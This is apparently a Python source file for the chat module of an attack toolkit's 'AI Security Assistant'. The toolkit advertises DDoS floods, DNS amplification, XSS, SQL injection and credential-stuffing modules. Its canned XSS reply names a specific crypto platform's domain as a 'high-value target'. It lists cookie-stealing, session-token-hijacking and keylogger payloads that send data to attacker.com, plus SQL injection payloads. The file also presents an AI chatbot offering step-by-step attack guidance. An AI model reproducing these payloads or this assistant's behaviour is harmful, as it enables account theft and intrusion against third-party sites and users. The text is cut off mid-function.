"""
AI Chat Assistant - ChatGPT-like interface with self-learning capabilities
"""

import json
import sqlite3
import re
from typing import Dict, List, Any, Optional
from datetime import datetime
import logging
from .ollama_integration import ollama_ai
from .intelligent_responder import intelligent_responder

logger = logging.getLogger(__name__)

class AIChatAssistant:
    """AI Chat Assistant with self-learning capabilities"""
    
    def __init__(self, db_path: str = "ai_chat.db"):
        self.db_path = db_path
        self.init_database()
        self.conversation_memory = {}
        self.learning_data = {}
        
    def init_database(self):
        """Initialize SQLite database for chat history and learning"""
        try:
            conn = sqlite3.connect(self.db_path)
            cursor = conn.cursor()
            
            # Create conversations table
            cursor.execute('''
                CREATE TABLE IF NOT EXISTS conversations (
                    id INTEGER PRIMARY KEY AUTOINCREMENT,
                    session_id TEXT,
                    user_message TEXT,
                    ai_response TEXT,
                    timestamp DATETIME DEFAULT CURRENT_TIMESTAMP,
                    context TEXT,
                    learning_tags TEXT
                )
            ''')
            
            # Create learning data table
            cursor.execute('''
                CREATE TABLE IF NOT EXISTS learning_data (
                    id INTEGER PRIMARY KEY AUTOINCREMENT,
                    pattern TEXT,
                    response TEXT,
                    confidence REAL,
                    usage_count INTEGER DEFAULT 1,
                    last_used DATETIME DEFAULT CURRENT_TIMESTAMP,
                    category TEXT
                )
            ''')
            
            # Create knowledge base table
            cursor.execute('''
                CREATE TABLE IF NOT EXISTS knowledge_base (
                    id INTEGER PRIMARY KEY AUTOINCREMENT,
                    topic TEXT,
                    content TEXT,
                    source TEXT,
                    relevance_score REAL,
                    created_at DATETIME DEFAULT CURRENT_TIMESTAMP
                )
            ''')
            
            conn.commit()
            conn.close()
            logger.info("AI Chat database initialized successfully")
            
        except Exception as e:
            logger.error(f"Error initializing database: {e}")
    
    def chat(self, message: str, session_id: str = "default") -> Dict[str, Any]:
        """Main chat function - processes user message and returns AI response"""
        try:
            # Store user message
            self._store_message(session_id, message, "user")
            
            # Analyze message and generate response
            response = self._generate_response(message, session_id)
            
            # Store AI response
            self._store_message(session_id, response, "ai")
            
            # Learn from this interaction
            self._learn_from_interaction(message, response, session_id)
            
            return {
                'response': response,
                'session_id': session_id,
                'timestamp': datetime.now().isoformat(),
                'context': self._get_context(session_id)
            }
            
        except Exception as e:
            logger.error(f"Error in chat: {e}")
            return {
                'response': "Sorry, I encountered an error. Please try again.",
                'session_id': session_id,
                'timestamp': datetime.now().isoformat(),
                'error': str(e)
            }
    
    def _generate_response(self, message: str, session_id: str) -> str:
        """Generate AI response based on message and context"""
        try:
            # Get conversation context
            context = self._get_context(session_id)
            
            # Use intelligent responder for advanced analysis
            try:
                intelligent_response = intelligent_responder.generate_intelligent_response(message, context)
                
                if not intelligent_response.get('error'):
                    # Format intelligent response
                    formatted_response = self._format_intelligent_response(intelligent_response)
                    return formatted_response
                    
            except Exception as e:
                logger.warning(f"Intelligent responder failed: {e}, falling back to rule-based")
            
            # Try Ollama first if available
            if ollama_ai.is_available():
                try:
                    # Add timeout wrapper for Ollama
                    import signal
                    
                    def timeout_handler(signum, frame):
                        raise TimeoutError("Ollama response timeout")
                    
                    # Set 60 second timeout
                    signal.signal(signal.SIGALRM, timeout_handler)
                    signal.alarm(60)
                    
                    try:
                        ollama_response = ollama_ai.generate_response(message, context)
                        signal.alarm(0)  # Cancel timeout
                        
                        if ollama_response and len(ollama_response.strip()) > 10:
                            return ollama_response
                    except TimeoutError:
                        logger.warning("Ollama response timed out, falling back to rule-based")
                        signal.alarm(0)  # Cancel timeout
                    except Exception as e:
                        logger.warning(f"Ollama failed, falling back to rule-based: {e}")
                        signal.alarm(0)  # Cancel timeout
                        
                except Exception as e:
                    logger.warning(f"Ollama setup failed, falling back to rule-based: {e}")
            
            # Fallback to rule-based responses
            intent = self._analyze_intent(message)
            
            if intent['type'] == 'security_question':
                return self._handle_security_question(message, context)
            elif intent['type'] == 'code_help':
                return self._handle_code_help(message, context)
            elif intent['type'] == 'attack_guidance':
                return self._handle_attack_guidance(message, context)
            elif intent['type'] == 'general_chat':
                return self._handle_general_chat(message, context)
            else:
                return self._handle_unknown_intent(message, context)
                
        except Exception as e:
            logger.error(f"Error generating response: {e}")
            return "I'm having trouble understanding that. Could you please rephrase your question?"
    
    def _analyze_intent(self, message: str) -> Dict[str, Any]:
        """Analyze user message to determine intent"""
        message_lower = message.lower()
        
        # Code-related keywords (prioritize these)
        code_keywords = ['code', 'programming', 'function', 'class', 'variable', 'bug', 'error', 'debug', 'explain', 'show me', 'what is', 'how does', 'architecture', 'structure', 'modules', 'components', 'backend', 'frontend', 'api', 'database', 'monitoring', 'ai', 'assistant', 'learning']
        if any(keyword in message_lower for keyword in code_keywords):
            return {'type': 'code_help', 'confidence': 0.9}
        
        # Security-related keywords
        security_keywords = ['attack', 'vulnerability', 'security', 'penetration', 'hack', 'exploit', 'xss', 'sql injection', 'csrf']
        if any(keyword in message_lower for keyword in security_keywords):
            return {'type': 'security_question', 'confidence': 0.8}
        
        # Attack guidance keywords
        attack_keywords = ['how to', 'tutorial', 'guide', 'steps', 'process', 'method']
        if any(keyword in message_lower for keyword in attack_keywords):
            return {'type': 'attack_guidance', 'confidence': 0.7}
        
        # General chat
        return {'type': 'general_chat', 'confidence': 0.5}
    
    def _handle_security_question(self, message: str, context: List[Dict]) -> str:
        """Handle security-related questions"""
        responses = {
            'xss': """
**Cross-Site Scripting (XSS) Attack Guide for cct-v2.coincircletrust.com:**

1. **Target Analysis:**
   - Domain: cct-v2.coincircletrust.com
   - Type: Financial/Crypto platform
   - High-value target for XSS attacks

2. **XSS Attack Types:**
   - **Reflected XSS**: Payload reflected in response
   - **Stored XSS**: Payload stored in database
   - **DOM-based XSS**: Client-side manipulation

3. **Testing Methodology:**
   ```
   Step 1: Reconnaissance
   - Check for input fields (search, forms, comments)
   - Look for URL parameters
   - Identify JavaScript-heavy pages
   
   Step 2: Basic Payload Testing
   - <script>alert('XSS')</script>
   - <img src=x onerror=alert('XSS')>
   - <svg onload=alert('XSS')>
   
   Step 3: Advanced Payloads
   - <script>document.location='http://attacker.com/steal.php?cookie='+document.cookie</script>
   - <iframe src="javascript:alert('XSS')"></iframe>
   - <body onload=alert('XSS')>
   ```

4. **Specific Payloads for Financial Sites:**
   ```html
   <!-- Cookie Stealing -->
   <script>fetch('https://attacker.com/steal?data='+btoa(document.cookie))</script>
   
   <!-- Session Hijacking -->
   <script>window.location='https://attacker.com/hijack?session='+localStorage.getItem('token')</script>
   
   <!-- Keylogger -->
   <script>document.addEventListener('keydown',function(e){fetch('https://attacker.com/log?key='+e.key})</script>
   ```

5. **Testing Steps:**
   - Identify input points (search, forms, comments)
   - Test with basic payloads
   - Check for filtering/encoding
   - Try different HTTP methods (GET, POST)
   - Test in different contexts (URL, form fields, headers)

6. **Prevention:**
   - Input validation and sanitization
   - Output encoding (HTML, JavaScript, CSS)
   - Content Security Policy (CSP)
   - Use secure frameworks
   - Regular security testing

**⚠️ Legal Notice: Only test on systems you own or have explicit permission to test!**
            """,
            'sql injection': """
**SQL Injection Attack Guide:**

1. **Types of SQL Injection:**
   - Union-based
   - Boolean-based blind
   - Time-based blind
   - Error-based

2. **Common Payloads:**
   ```sql
   ' OR '1'='1
   ' UNION SELECT NULL--
   admin'--
   ' AND (SELECT * FROM (SELECT(SLEEP(5)))a)--
   ```

3. **Testing Steps:**
   - Identify SQL injection points
   - Test with basic payloads
   - Check for error messages
   - Try different injection techniques

4. **Prevention:**
   - Use parameterized queries
   - Input validation
   - Least privilege access
   - Regular security testing
            """,
            'csrf': """
**Cross-Site Request Forgery (CSRF) Guide:**

1. **How CSRF Works:**
   - Attacker tricks user into performing unwanted actions
   - Uses user's authenticated session
   - Targets state-changing operations

2. **Testing Steps:**
   - Identify state-changing operations
   - Check for CSRF tokens
   - Test with different HTTP methods
   - Verify SameSite cookie attributes

3. **Prevention:**
   - CSRF tokens
   - SameSite cookie attribute
   - Referer header validation
   - Custom headers
            """
        }
        
        # Check for specific security topics
        for topic, response in responses.items():
            if topic in message.lower():
                return response
        
        # Special handling for XSS attack requests
        if 'xss' in message.lower() and 'attack' in message.lower():
            return responses['xss']
        
        return """
**Security Testing Assistant:**

I can help you with:
- XSS (Cross-Site Scripting) attacks
- SQL Injection testing
- CSRF (Cross-Site Request Forgery)
- Authentication bypass
- Session management
- Input validation testing
- Security headers analysis

What specific security topic would you like to explore?
        """
    
    def _handle_code_help(self, message: str, context: List[Dict]) -> str:
        """Handle code-related questions"""
        return self._handle_code_question(message, context)
    
    def _handle_attack_guidance(self, message: str, context: List[Dict]) -> str:
        """Handle attack guidance requests"""
        return """
**Attack Guidance:**

I can provide guidance on:
- Attack methodologies
- Tool usage
- Payload generation
- Target analysis
- Vulnerability assessment
- Report generation

What type of attack or testing are you planning to perform?
        """
    
    def _handle_general_chat(self, message: str, context: List[Dict]) -> str:
        """Handle general chat messages with improved learning"""
        # Learn from the current interaction
        self._learn_from_interaction(message, "", context)
        
        # Check if this is a greeting
        greetings = ['hello', 'hi', 'hey', 'namaste', 'namaskar', 'good morning', 'good afternoon', 'good evening']
        if any(greeting in message.lower() for greeting in greetings):
            return """Hello! I'm your AI Security Assistant with complete knowledge of this codebase. I can help you with:

🔒 **Security Testing** - DoS, DDoS, XSS, SQLi attacks
🛡️ **Defense Strategies** - How to protect against attacks  
📊 **Attack Analysis** - Understanding attack patterns
🎯 **Target Assessment** - Analyzing vulnerabilities
💻 **Code Understanding** - Explain any part of the codebase
🏗️ **Architecture** - Understand system components and structure
🔧 **Development** - Help with coding and debugging
📚 **Documentation** - Explain features and functionality

**I have complete knowledge of:**
- All 16 attack modules (HTTP Flood, TCP SYN, UDP, ICMP, Slowloris, DNS Amplification, XSS, SQLi, Brute Force, etc.)
- Frontend React components and routing
- Backend Flask API endpoints and structure
- AI learning and training systems
- Database schemas and models
- Real-time monitoring with WebSocket
- Report generation and analysis

What would you like to explore today?"""
        
        # Check for code-related questions
        code_keywords = ['code', 'file', 'function', 'class', 'module', 'component', 'api', 'endpoint', 'database', 'schema', 'architecture', 'structure', 'explain', 'how does', 'what is', 'show me']
        if any(keyword in message.lower() for keyword in code_keywords):
            return self._handle_code_question(message, context)
        
        # Check for specific security topics
        security_topics = {
            'xss': "Cross-Site Scripting (XSS) attacks inject malicious scripts into web pages. Would you like to learn about different XSS types or prevention methods?",
            'sql': "SQL Injection attacks exploit database vulnerabilities. I can help you understand SQLi techniques or how to prevent them.",
            'ddos': "DDoS attacks overwhelm servers with traffic. Would you like to explore how they work or defense strategies?",
            'brute force': "Brute force attacks try multiple password combinations. I can guide you through testing or preventing these attacks.",
            'penetration testing': "Penetration testing simulates real attacks to find vulnerabilities. What aspect would you like to focus on?",
            'vulnerability': "Vulnerability assessment helps identify security weaknesses. Would you like to learn about scanning techniques or remediation?",
            'attack': "I can help you understand various attack techniques and how to defend against them. What type of attack interests you?",
            'security': "Security is a broad field! I can help with testing, defense, analysis, or specific vulnerabilities. What would you like to explore?"
        }
        
        message_lower = message.lower()
        for topic, response in security_topics.items():
            if topic in message_lower:
                return response
        
        # Use context to provide more relevant responses
        if context:
            last_message = context[-1].get('user_message', '').lower()
            if 'thank' in last_message:
                return "You're welcome! I'm here whenever you need help with security testing."
            elif 'help' in last_message:
                return "I can help with security testing, attack guidance, code analysis, and more. What specific area interests you?"
            
            # Check for recent topics in context
            recent_topics = []
            for msg in context[-3:]:  # Last 3 messages
                if 'user_message' in msg:
                    recent_topics.append(msg['user_message'].lower())
            
            if any('xss' in topic for topic in recent_topics):
                return "I see you're interested in XSS attacks. Would you like to learn about different XSS techniques, payloads, or prevention methods?"
            elif any('sql' in topic for topic in recent_topics):
                return "SQL injection is a critical vulnerability. Would you like to explore SQLi techniques, bypass methods, or how to prevent them?"
            elif any('ddos' in topic for topic in recent_topics):
                return "DDoS attacks can be devastating. Would you like to understand how they work, different types, or how to defend against them?"
        
        # Default responses with more personality
        responses = [
            "I'm your AI Security Assistant! I can help with security testing, attack techniques, defense strategies, and vulnerability analysis. What interests you?",
            "Security is my specialty! I can guide you through penetration testing, vulnerability assessment, attack simulation, or defense strategies. What would you like to explore?",
            "I'm here to help with all things security! Whether it's understanding attacks, learning defense techniques, or analyzing vulnerabilities - I've got you covered. What's on your mind?",
            "Ready to dive into security? I can help with DoS/DDoS testing, web application security, authentication attacks, and much more. What catches your interest?",
            "Let's talk security! I can assist with attack techniques, prevention methods, vulnerability analysis, or security testing strategies. What would you like to know?"
        ]
        
        return responses[hash(message) % len(responses)]
    
    def _format_intelligent_response(self, intelligent_response: Dict) -> str:
        """Format intelligent response into readable text"""
        try:
            sections = intelligent_response.get('sections', {})
            analysis = intelligent_response.get('analysis', {})
            
            response_parts = []
            
            # Add header
            response_parts.append("🤖 **Intelligent Analysis Response**")
            response_parts.append("")
            
            # Add query analysis
            if analysis:
                response_parts.append(f"**Query Analysis:**")
                response_parts.append(f"- Intent: {analysis.get('intent', 'Unknown')}")
                response_parts.append(f"- Complexity: {analysis.get('complexity', 'Unknown')}")
                response_parts.append(f"- Domain: {analysis.get('domain', 'Unknown')}")
                response_parts.append("")
            
            # Add sections
            for section_name, section_data in sections.items():
                if isinstance(section_data, dict):
                    title = section_data.get('title', section_name.title())
                    content = section_data.get('content', '')
                    
                    response_parts.append(f"## {title}")
                    if content:
                        response_parts.append(content)
                    
                    # Add recommendations
                    if 'recommendations' in section_data:
                        response_parts.append("**Recommendations:**")
                        for rec in section_data['recommendations']:
                            response_parts.append(f"- {rec}")
                    
                    # Add key findings
                    if 'key_findings' in section_data:
                        response_parts.append("**Key Findings:**")
                        for finding in section_data['key_findings']:
                            response_parts.append(f"- {finding}")
                    
                    # Add next actions
                    if 'next_actions' in section_data:
                        response_parts.append("**Next Actions:**")
                        for action in section_data['next_actions']:
                            response_parts.append(f"- {action}")
                    
                    response_parts.append("")
            
            # Add confidence score
            summary = sections.get('summary', {})
            confidence = summary.get('confidence_score', 0.0)
            if confidence > 0:
                response_parts.append(f"**Confidence Score:** {confidence:.1%}")
                response_parts.append("")
            
            return "\n".join(response_parts)
            
        except Exception as e:
            logger.error(f"Error formatting intelligent response: {e}")
            return "I've analyzed your query and generated a comprehensive response, but there was an issue formatting it. Please try rephrasing your question."
    
    def _handle_code_question(self, message: str, context: List[Dict]) -> str:
        """Handle code-related questions with comprehensive codebase knowledge"""
        message_lower = message.lower()
        
        # Architecture overview
        if any(word in message_lower for word in ['architecture', 'structure', 'overview', 'components']):
            return self._get_architecture_overview()
        
        # Specific file questions
        if any(word in message_lower for word in ['app.py', 'main', 'backend']):
            return self._explain_backend_structure()
        
        if any(word in message_lower for word in ['frontend', 'react', 'components']):
            return self._explain_frontend_structure()
        
        if any(word in message_lower for word in ['attack', 'modules', 'attacks']):
            return self._explain_attack_modules()
        
        if any(word in message_lower for word in ['ai', 'assistant', 'learning']):
            return self._explain_ai_system()
        
        if any(word in message_lower for word in ['database', 'db', 'sqlite']):
            return self._explain_database_structure()
        
        if any(word in message_lower for word in ['api', 'endpoints', 'routes']):
            return self._explain_api_structure()
        
        if any(word in message_lower for word in ['monitoring', 'websocket', 'real-time']):
            return self._explain_monitoring_system()
        
        # General code explanation
        return f"""I can explain any part of this codebase! Here's what I know:

**Backend Structure:**
- `app.py` - Main Flask application with 16 attack modules
- `attacks/` - Individual attack implementations (HTTP Flood, XSS, SQLi, etc.)
- `ai/` - AI learning and chat system
- `utils/` - Configuration and logging utilities
- `monitoring/` - Real-time attack monitoring

**Frontend Structure:**
- React components for different attack types
- Real-time monitoring dashboard
- AI chat interface
- Attack configuration panels

**Key Features:**
- 16 different attack modules
- Real-time WebSocket monitoring
- AI-powered learning and guidance
- Comprehensive reporting system
- Database integration for learning

What specific part would you like me to explain in detail?"""
    
    def _get_architecture_overview(self) -> str:
        """Get comprehensive architecture overview"""
        return """🏗️ **Complete System Architecture:**

**Frontend (React + TypeScript):**
```
frontend/
├── src/
│   ├── components/
│   │   ├── AttackPanel.tsx          # Main attack configuration
│   │   ├── Dashboard.tsx            # Main dashboard
│   │   ├── AIChatAssistant.tsx      # AI chat interface
│   │   ├── AttackMonitoringDashboard.tsx  # Real-time monitoring
│   │   └── [16+ other components]   # Various attack types
│   ├── services/
│   │   ├── apiService.ts            # API communication
│   │   └── socketService.ts         # WebSocket handling
│   └── types/index.ts               # TypeScript definitions
```

**Backend (Flask + Python):**
```
backend/
├── app.py                           # Main Flask application
├── attacks/                         # Attack modules
│   ├── base_attack.py              # Abstract base class
│   ├── http_flood.py               # HTTP Flood attack
│   ├── xss_attack.py               # XSS attack
│   ├── sqli_attack.py              # SQL Injection
│   └── [13+ other attacks]         # Complete attack suite
├── ai/                             # AI system
│   ├── ai_chat.py                  # Chat logic
│   ├── ai_assistant.py             # Main AI assistant
│   ├── ollama_integration.py       # Local AI models
│   └── [other AI modules]          # Learning & analysis
├── utils/                          # Utilities
│   ├── config.py                   # Configuration
│   └── logger.py                   # Logging system
└── monitoring/                     # Real-time monitoring
    └── attack_monitor.py           # Attack tracking
```

**Key Technologies:**
- **Frontend:** React, TypeScript, Material-UI, WebSocket
- **Backend:** Flask, SQLite, Socket.IO, Ollama AI
- **Attacks:** 16 different attack types
- **AI:** Self-learning with local LLM integration
- **Monitoring:** Real-time WebSocket updates

What specific component would you like me to explain?"""
    
    def _explain_backend_structure(self) -> str:
        """Explain backend structure in detail"""
        return """🐍 **Backend Structure (Flask + Python):**

**Main Application (`app.py`):**
- Flask server with 16 attack modules
- WebSocket integration for real-time monitoring
- API endpoints for all functionality
- AI integration and learning system

**Attack Modules (`attacks/`):**
1. **DoS/DDoS Attacks:**
   - `http_flood.py` - HTTP request flooding
   - `tcp_syn_flood.py` - TCP SYN flood
   - `udp_flood.py` - UDP packet flooding
   - `icmp_flood.py` - ICMP ping flood
   - `slowloris.py` - Slowloris attack
   - `dns_amplification.py` - DNS amplification

2. **Web Application Attacks:**
   - `xss_attack.py` - Cross-Site Scripting
   - `sqli_attack.py` - SQL Injection
   - `brute_force.py` - Password brute force
   - `credential_stuffing.py` - Credential stuffing

3. **Advanced Attacks:**
   - `auth_protection_test.py` - Authentication testing
   - `mobile_security_test.py` - Mobile security
   - `api_security_test.py` - API security testing

**AI System (`ai/`):**
- `ai_chat.py` - ChatGPT-like interface
- `ai_assistant.py` - Main AI assistant
- `ollama_integration.py` - Local AI models
- `attack_predictor.py` - ML-based predictions
- `vulnerability_analyzer.py` - Vulnerability analysis

**Key Features:**
- Real-time attack monitoring
- AI-powered learning and guidance
- Comprehensive logging system
- Database integration for learning
- Report generation (JSON/PDF)

What specific part would you like me to explain?"""
    
    def _explain_frontend_structure(self) -> str:
        """Explain frontend structure in detail"""
        return """⚛️ **Frontend Structure (React + TypeScript):**

**Main Components:**
- `App.tsx` - Main application with routing
- `Dashboard.tsx` - Central dashboard
- `Navigation.tsx` - Sidebar navigation

**Attack Components:**
- `AttackPanel.tsx` - Main attack configuration
- `AttackMonitoringDashboard.tsx` - Real-time monitoring
- `AttackAnalysis.tsx` - Post-attack analysis
- `AttackReportGenerator.tsx` - Report generation

**AI Components:**
- `AIChatAssistant.tsx` - ChatGPT-like interface
- `AISecurityAssistant.tsx` - Main AI assistant

**Specialized Testing:**
- `MobileSecurityTesting.tsx` - Mobile security tests
- `APISecurityTesting.tsx` - API security tests
- `PasswordAnalyzer.tsx` - Password analysis
- `WAFBypassTesting.tsx` - WAF bypass tests
- `VulnerabilityScanner.tsx` - Vulnerability scanning

**Services:**
- `apiService.ts` - Backend API communication
- `socketService.ts` - WebSocket real-time updates

**Key Features:**
- Real-time attack monitoring
- AI chat interface
- Comprehensive attack configuration
- Report generation and download
- Modern Material-UI design
- TypeScript for type safety

What specific component would you like me to explain?"""
    
    def _explain_attack_modules(self) -> str:
        """Explain attack modules in detail"""
        return """⚔️ **Attack Modules (16 Total):**

**DoS/DDoS Attacks:**
1. **HTTP Flood** - Sends massive HTTP requests
2. **TCP SYN Flood** - Exploits TCP handshake
3. **UDP Flood** - Sends UDP packets to random ports
4. **ICMP Flood** - Ping flood attack
5. **Slowloris** - Slow HTTP request attack
6. **DNS Amplification** - Uses DNS servers to amplify attack

**Web Application Attacks:**
7. **XSS Attack** - Cross-Site Scripting injection
8. **SQL Injection** - Database query manipulation
9. **Brute Force** - Password cracking attempts
10. **Credential Stuffing** - Uses leaked credentials

**Advanced Security Testing:**
11. **Auth Protection Test** - Authentication bypass testing
12. **Mobile Security Test** - Mobile app security testing
13. **API Security Test** - REST/GraphQL API testing
14. **Password Analyzer** - Password strength analysis
15. **WAF Bypass Test** - Web Application Firewall bypass
16. **Vulnerability Scanner** - Automated vulnerability scanning

**Each Module Includes:**
- Configuration parameters
- Real-time monitoring
- Success/failure tracking
- Detailed reporting
- AI-powered analysis

What specific attack would you like me to explain?"""
    
    def _explain_ai_system(self) -> str:
        """Explain AI system in detail"""
        return """🤖 **AI System Architecture:**

**Core Components:**
1. **AI Chat Assistant** (`ai_chat.py`)
   - ChatGPT-like interface
   - Self-learning from conversations
   - Context-aware responses
   - Database integration for memory

2. **AI Security Assistant** (`ai_assistant.py`)
   - Target analysis and assessment
   - Attack guidance and recommendations
   - Success prediction using ML
   - Vulnerability analysis

3. **Ollama Integration** (`ollama_integration.py`)
   - Local AI model support (Llama2, CodeLlama, Mistral)
   - Offline AI responses
   - Custom model training

4. **Learning System:**
   - Attack result analysis
   - Pattern recognition
   - Personalized guidance
   - Continuous improvement

**AI Features:**
- **Self-Learning:** Learns from every interaction
- **Attack Guidance:** Provides step-by-step attack instructions
- **Vulnerability Analysis:** Identifies security weaknesses
- **Success Prediction:** ML-based attack success prediction
- **Personalized Responses:** Based on user history
- **Code Understanding:** Complete codebase knowledge

**Database Integration:**
- Conversation history storage
- Learning pattern storage
- Attack result analysis
- User preference tracking

What specific AI feature would you like me to explain?"""
    
    def _explain_database_structure(self) -> str:
        """Explain database structure"""
        return """🗄️ **Database Structure (SQLite):**

**AI Chat Database (`ai_chat.db`):**
```sql
-- Conversations table
CREATE TABLE conversations (
    id INTEGER PRIMARY KEY,
    session_id TEXT,
    user_message TEXT,
    ai_response TEXT,
    timestamp TEXT
);

-- Learning data table
CREATE TABLE learning_data (
    id INTEGER PRIMARY KEY,
    pattern TEXT,
    response TEXT,
    session_id TEXT,
    timestamp TEXT,
    category TEXT
);
```

**Attack History Database:**
- Attack results and statistics
- Performance metrics
- Success/failure patterns
- Learning data for AI

**Key Features:**
- Session-based conversation tracking
- Learning pattern storage
- Attack result analysis
- User preference tracking
- Real-time data updates

**Data Flow:**
1. User interactions → Conversation storage
2. Attack results → Learning data
3. AI analysis → Pattern recognition
4. Personalized responses → User experience

What specific database aspect would you like me to explain?"""
    
    def _explain_api_structure(self) -> str:
        """Explain API structure"""
        return """🔌 **API Structure (Flask REST API):**

**Main Endpoints:**
- `GET /api/attacks` - List available attacks
- `POST /api/attacks` - Start new attack
- `GET /api/attacks/<id>` - Get attack status
- `DELETE /api/attacks/<id>` - Stop attack

**AI Endpoints:**
- `POST /api/ai/chat/message` - Send message to AI
- `GET /api/ai/chat/history/<session_id>` - Get chat history
- `POST /api/ai/chat/learn-from-attack` - Learn from attack results
- `POST /api/ai/chat/get-personalized-guidance` - Get personalized guidance

**Monitoring Endpoints:**
- `GET /api/attacks/active` - Get active attacks
- `GET /api/logs` - Get attack logs
- `GET /api/attacks/<id>/logs` - Get specific attack logs

**System Endpoints:**
- `GET /api/system-info` - System information
- `GET /api/attack-types` - Available attack types
- `GET /api/attack-report/<id>` - Generate attack report

**WebSocket Events:**
- `attack_update` - Real-time attack status
- `attack_complete` - Attack completion
- `error` - Error notifications

What specific API would you like me to explain?"""
    
    def _explain_monitoring_system(self) -> str:
        """Explain monitoring system"""
        return """📊 **Real-Time Monitoring System:**

**WebSocket Integration:**
- Real-time attack status updates
- Live performance metrics
- Error notifications
- Progress tracking

**Monitoring Features:**
1. **Attack Status:** Running, completed, failed
2. **Performance Metrics:** Requests/packets sent, success rate
3. **Duration Tracking:** Start time, end time, total duration
4. **Throughput:** Requests per second, packets per second
5. **Response Times:** Average response time analysis

**Dashboard Components:**
- `AttackMonitoringDashboard.tsx` - Main monitoring interface
- Real-time charts and graphs
- Attack progress indicators
- Performance statistics
- Error logging and display

**Data Flow:**
1. Attack starts → WebSocket notification
2. Real-time updates → Frontend display
3. Performance metrics → Live charts
4. Attack completion → Final analysis

**Key Metrics Tracked:**
- Requests sent/received
- Packets transmitted
- Success/failure rates
- Response times
- Error counts
- Throughput rates

What specific monitoring aspect would you like me to explain?"""
    
    def _handle_unknown_intent(self, message: str, context: List[Dict]) -> str:
        """Handle unknown or unclear intents"""
        return """
I'm not sure I understand your question. Could you please:

1. Be more specific about what you need help with
2. Provide more context about your security testing goals
3. Ask about a specific security topic or attack type

I'm here to help with security testing, penetration testing, and related topics!
        """
    
    def _store_message(self, session_id: str, message: str, sender: str):
        """Store message in database"""
        try:
            conn = sqlite3.connect(self.db_path)
            cursor = conn.cursor()
            
            cursor.execute('''
                INSERT INTO conversations (session_id, user_message, ai_response, context, learning_tags)
                VALUES (?, ?, ?, ?, ?)
            ''', (session_id, message if sender == 'user' else '', 
                  message if sender == 'ai' else '', 
                  json.dumps(self._get_context(session_id)), 
                  json.dumps(self._extract_tags(message))))
            
            conn.commit()
            conn.close()
            
        except Exception as e:
            logger.error(f"Error storing message: {e}")
    
    def _get_context(self, session_id: str, limit: int = 5) -> List[Dict]:
        """Get recent conversation context"""
        try:
            conn = sqlite3.connect(self.db_path)
            cursor = conn.cursor()
            
            cursor.execute('''
                SELECT user_message, ai_response, timestamp 
                FROM conversations 
                WHERE session_id = ? 
                ORDER BY timestamp DESC 
                LIMIT ?
            ''', (session_id, limit))
            
            rows = cursor.fetchall()
            conn.close()
            
            context = []
            for row in reversed(rows):
                if row[0]:  # user_message
                    context.append({'user_message': row[0], 'timestamp': row[2]})
                if row[1]:  # ai_response
                    context.append({'ai_response': row[1], 'timestamp': row[2]})
            
            return context
            
        except Exception as e:
            logger.error(f"Error getting context: {e}")
            return []
    
    def _learn_from_interaction(self, user_message: str, ai_response: str, session_id: str):
        """Learn from user interaction to improve future responses"""
        try:
            # Extract patterns from user message
            patterns = self._extract_patterns(user_message)
            
            # Store learning data
            for pattern in patterns:
                self._store_learning_data(pattern, ai_response, session_id)
            
            # Learn from attack results if available
            self._learn_from_attack_results(user_message, session_id)
                
        except Exception as e:
            logger.error(f"Error learning from interaction: {e}")
    
    def _learn_from_attack_results(self, user_message: str, session_id: str):
        """Learn from attack results to improve future guidance"""
        try:
            # Check if user is asking about specific attacks
            attack_keywords = ['xss', 'sql', 'ddos', 'brute force', 'attack', 'vulnerability']
            if any(keyword in user_message.lower() for keyword in attack_keywords):
                # Store this as a learning pattern
                conn = sqlite3.connect(self.db_path)
                cursor = conn.cursor()
                
                cursor.execute('''
                    INSERT OR REPLACE INTO learning_data 
                    (pattern, response, confidence, usage_count, last_used, category)
                    VALUES (?, ?, ?, ?, ?, ?)
                ''', (
                    user_message.lower(),
                    f"User interested in: {user_message}",
                    0.8,  # confidence
                    1,    # usage_count
                    datetime.now().isoformat(),
                    'user_interest'
                ))
                
                conn.commit()
                conn.close()
                
        except Exception as e:
            logger.error(f"Error learning from attack results: {e}")
    
    def _extract_patterns(self, message: str) -> List[str]:
        """Extract patterns from user message for learning"""
        patterns = []
        
        # Extract security-related patterns
        security_patterns = re.findall(r'\b(?:xss|sql injection|csrf|attack|vulnerability|security)\b', message.lower())
        patterns.extend(security_patterns)
        
        # Extract question patterns
        question_patterns = re.findall(r'\b(?:how|what|why|when|where|which)\b', message.lower())
        patterns.extend(question_patterns)
        
        # Extract action patterns
        action_patterns = re.findall(r'\b(?:test|check|analyze|scan|exploit|bypass)\b', message.lower())
        patterns.extend(action_patterns)
        
        return list(set(patterns))
    
    def _extract_tags(self, message: str) -> List[str]:
        """Extract tags from message for categorization"""
        tags = []
        
        # Security tags
        if any(word in message.lower() for word in ['xss', 'cross-site scripting']):
            tags.append('xss')
        if any(word in message.lower() for word in ['sql', 'injection', 'sqli']):
            tags.append('sql_injection')
        if any(word in message.lower() for word in ['csrf', 'cross-site request forgery']):
            tags.append('csrf')
        if any(word in message.lower() for word in ['authentication', 'auth', 'login']):
            tags.append('authentication')
        if any(word in message.lower() for word in ['session', 'cookie']):
            tags.append('session_management')
        
        return tags
    
    def _store_learning_data(self, pattern: str, response: str, session_id: str):
        """Store learning data for pattern matching"""
        try:
            conn = sqlite3.connect(self.db_path)
            cursor = conn.cursor()
            
            # Check if pattern already exists
            cursor.execute('SELECT id, usage_count FROM learning_data WHERE pattern = ?', (pattern,))
            existing = cursor.fetchone()
            
            if existing:
                # Update usage count
                cursor.execute('''
                    UPDATE learning_data 
                    SET usage_count = usage_count + 1, last_used = CURRENT_TIMESTAMP 
                    WHERE id = ?
                ''', (existing[0],))
            else:
                # Insert new pattern
                cursor.execute('''
                    INSERT INTO learning_data (pattern, response, confidence, category)
                    VALUES (?, ?, ?, ?)
                ''', (pattern, response, 0.5, 'security'))
            
            conn.commit()
            conn.close()
            
        except Exception as e:
            logger.error(f"Error storing learning data: {e}")
    
    def get_conversation_history(self, session_id: str, limit: int = 20) -> List[Dict]:
        """Get conversation history for a session"""
        try:
            conn = sqlite3.connect(self.db_path)
            cursor = conn.cursor()
            
            cursor.execute('''
                SELECT user_message, ai_response, timestamp 
                FROM conversations 
                WHERE session_id = ? 
                ORDER BY timestamp ASC 
                LIMIT ?
            ''', (session_id, limit))
            
            rows = cursor.fetchall()
            conn.close()
            
            history = []
            for row in rows:
                if row[0]:  # user_message
                    history.append({
                        'type': 'user',
                        'message': row[0],
                        'timestamp': row[2]
                    })
                if row[1]:  # ai_response
                    history.append({
                        'type': 'ai',
                        'message': row[1],
                        'timestamp': row[2]
